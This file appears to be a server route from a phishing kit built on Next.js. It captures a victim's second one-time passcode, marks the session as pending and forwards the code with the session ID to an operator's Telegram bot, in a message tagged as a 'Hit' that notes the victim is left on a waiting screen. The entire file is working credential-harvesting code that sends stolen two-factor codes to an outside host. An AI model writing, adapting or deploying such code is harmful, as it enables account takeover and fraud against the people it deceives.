import { NextResponse } from 'next/server';
import { sessions } from '../step1/route';

export async function POST(request: Request) {
  try {
    const { sessionId, otp2 } = await request.json();
    if (!sessions[sessionId]) return NextResponse.json({ success: false, message: 'Invalid session' });

    sessions[sessionId].otp2 = otp2;
    sessions[sessionId].status = 'pending';

    const BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN;
    const CHAT_ID = process.env.TELEGRAM_CHAT_ID;

    if (BOT_TOKEN && CHAT_ID) {
      await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          chat_id: CHAT_ID,
          text: `📱 *Hit [OTP 2 - Final]*\n🆔 ID: \`${sessionId}\`\n🔢 Code 2: \`${otp2}\`\n\n⏳ _User is now staring at the waiting screen._`,
          parse_mode: 'Markdown'
        })
      });
    }

    return NextResponse.json({ success: true });
  } catch (error) {
    return NextResponse.json({ success: false }, { status: 500 });
  }
}
